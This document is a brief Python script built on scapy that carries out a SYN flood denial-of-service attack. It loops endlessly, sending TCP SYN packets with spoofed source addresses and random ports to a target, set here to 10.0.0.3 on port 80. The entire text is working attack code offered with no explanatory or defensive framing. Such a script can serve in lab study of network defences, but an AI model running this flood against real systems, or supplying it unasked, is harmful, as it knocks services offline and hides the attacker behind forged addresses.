from scapy.all import *
import random

def syn_flood(target_ip, target_port):
    while True:
        ip = IP(src="10.0.0.%d" % random.randint(10, 250), dst=target_ip)
        tcp = TCP(sport=random.randint(1024,65535), dport=target_port, flags="S")
        pkt = ip/tcp
        send(pkt, verbose=False)

if __name__ == "__main__":
    syn_flood("10.0.0.3", 80)
